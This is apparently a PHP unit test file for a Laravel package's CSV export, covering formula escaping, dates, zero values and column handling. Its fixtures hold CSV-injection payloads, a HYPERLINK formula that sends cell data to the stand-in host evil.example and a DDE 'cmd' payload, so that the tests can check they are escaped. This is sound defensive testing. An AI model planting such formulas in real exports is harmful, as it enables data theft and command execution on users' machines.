<?php

namespace audunru\ExportResponse\Tests\Unit;

use audunru\ExportResponse\Tests\TestCase;
use DateTimeImmutable;
use Illuminate\Support\LazyCollection;
use Illuminate\Testing\TestResponse;

class CollectionToCsvTest extends TestCase
{
    private const ROWS = [
        ['id' => 1, 'name' => '=HYPERLINK("https://evil.example/?x="&A1,"Click")', '=key' => 'Navn', 'amount' => -5, 'meta' => null],
        ['id' => 2, 'name' => "+cmd|' /C calc'!A0", '=key' => '@SUM(A1)', 'amount' => '-5', 'meta' => '-1+2'],
        ['id' => 3, 'name' => "\tfoo", '=key' => "\rfoo", 'amount' => '+1.5', 'meta' => 'Noe annet'],
    ];

    private const EXPECTED = [
        ['id', 'name', "'=key", 'amount', 'meta'],
        ['1', '\'=HYPERLINK("https://evil.example/?x="&A1,"Click")', 'Navn', '-5', ''],
        ['2', "'+cmd|' /C calc'!A0", "'@SUM(A1)", '-5', "'-1+2"],
        ['3', "'\tfoo", "'\rfoo", '+1.5', 'Noe annet'],
    ];

    public function test_it_does_not_escape_formula_characters_by_default()
    {
        $response = new TestResponse(collect([['=key' => '=1+1', 'amount' => '-5,00']])->toCsv('filename.csv'));

        $this->assertEquals([['=key', 'amount'], ['=1+1', '-5,00']], $this->parseCsv($response->streamedContent()));
    }

    public function test_it_escapes_formula_characters()
    {
        config(['export-response.escape-csv-formulas' => true]);
        $response = new TestResponse(collect(self::ROWS)->toCsv('filename.csv'));

        $this->assertEquals(self::EXPECTED, $this->parseCsv($response->streamedContent()));
    }

    public function test_it_escapes_formula_characters_from_lazy_collection()
    {
        config(['export-response.escape-csv-formulas' => true]);
        $response = new TestResponse(LazyCollection::make(self::ROWS)->toCsv('filename.csv'));

        $this->assertEquals(self::EXPECTED, $this->parseCsv($response->streamedContent()));
    }

    public function test_it_keeps_zero_values()
    {
        $response = new TestResponse(collect([['int' => 0, 'float' => 0.0, 'string' => '0', 'false' => false]])->toCsv('filename.csv'));

        $this->assertSame([['int', 'float', 'string', 'false'], ['0', '0', '0', '']], $this->parseCsv($response->streamedContent()));
    }

    public function test_it_writes_dates_as_iso_8601()
    {
        $response = new TestResponse(collect([
            ['date' => new DateTimeImmutable('2026-01-02 UTC'), 'datetime' => new DateTimeImmutable('2026-01-02 13:14:15 UTC')],
        ])->toCsv('filename.csv'));

        $this->assertSame(
            [['date', 'datetime'], ['2026-01-02T00:00:00+00:00', '2026-01-02T13:14:15+00:00']],
            $this->parseCsv($response->streamedContent())
        );
    }

    public function test_it_writes_nothing_from_empty_collection_without_columns()
    {
        $response = new TestResponse(LazyCollection::make([])->toCsv('filename.csv'));

        $this->assertSame('', $response->streamedContent());
    }

    public function test_it_writes_header_row_from_empty_collection_with_columns()
    {
        $response = new TestResponse(LazyCollection::make([])->toCsv('filename.csv', columns: ['date', 'amount']));

        $this->assertSame([['date', 'amount']], $this->parseCsv($response->streamedContent()));
    }

    public function test_it_reads_lazy_collection_once_with_columns()
    {
        $reads = 0;
        $rows = LazyCollection::make(function () use (&$reads) {
            $reads++;
            yield ['id' => 1];
            yield ['id' => 2];
        });

        $response = new TestResponse($rows->toCsv('filename.csv', columns: ['id']));

        $this->assertSame([['id'], ['1'], ['2']], $this->parseCsv($response->streamedContent()));
        $this->assertSame(1, $reads);
    }

    public function test_it_writes_given_columns_in_order()
    {
        $response = new TestResponse(collect([
            ['id' => 1, 'name' => 'Navn', 'data' => ['foo' => 'bar']],
        ])->toCsv('filename.csv', columns: ['data.foo', 'missing', 'id']));

        $this->assertSame([['data.foo', 'missing', 'id'], ['bar', '', '1']], $this->parseCsv($response->streamedContent()));
    }

    public function test_it_matches_column_name_that_contains_a_dot()
    {
        $response = new TestResponse(collect([
            ['id' => 1, 'Price inc. VAT' => 125],
        ])->toCsv('filename.csv', columns: ['Price inc. VAT']));

        $this->assertSame([['Price inc. VAT'], ['125']], $this->parseCsv($response->streamedContent()));
    }

    public function test_it_writes_repeated_column_once()
    {
        $response = new TestResponse(collect([
            ['id' => 1, 'name' => 'Navn', '2025' => 5],
        ])->toCsv('filename.csv', columns: ['2025', 2025, 'id', 'name', 'id']));

        $this->assertSame([['2025', 'id', 'name'], ['5', '1', 'Navn']], $this->parseCsv($response->streamedContent()));
    }

    public function test_it_escapes_formula_characters_in_given_columns()
    {
        config(['export-response.escape-csv-formulas' => true]);
        $response = new TestResponse(collect([['=key' => '=1+1']])->toCsv('filename.csv', columns: ['=key']));

        $this->assertSame([["'=key"], ["'=1+1"]], $this->parseCsv($response->streamedContent()));
    }

    private function parseCsv(string $content): array
    {
        $stream = fopen('php://memory', 'r+');
        fwrite($stream, $content);
        rewind($stream);

        $rows = [];
        while (($row = fgetcsv($stream, escape: '')) !== false) {
            $rows[] = $row;
        }
        fclose($stream);

        return $rows;
    }
}
